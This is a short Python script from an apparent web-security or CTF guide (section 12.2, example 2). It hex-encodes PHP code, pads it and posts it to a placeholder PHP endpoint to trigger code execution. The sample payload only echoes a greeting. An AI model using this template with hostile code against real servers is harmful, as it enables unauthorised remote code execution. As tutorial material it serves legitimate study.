# Demo for Guide 12.2 Example 2 Payload Generator | 手册 12.2 样例二 Payload 一键生成脚本（@Elvery）
# 用法 Usage: 修改 num、php_code 和目标 URL 后运行 python3 example2_payload.py
import requests
import base64

# 指定num参数和要执行的PHP代码
num = 5
php_code = 'echo "Hello, world!";'

# 把PHP代码转换为十六进制字符串
hex_code = php_code.encode().hex()

# 在字符串的开头和结尾加上num个任意字符
encoded_code = 'a'*num + hex_code + 'a'*num

# 发送POST请求
response = requests.post('http://your-target-url/path-to-php-file.php', data={
    'num': num,
    'Qxi*37yz': encoded_code,
})

# 打印服务器的响应
print(response.text)
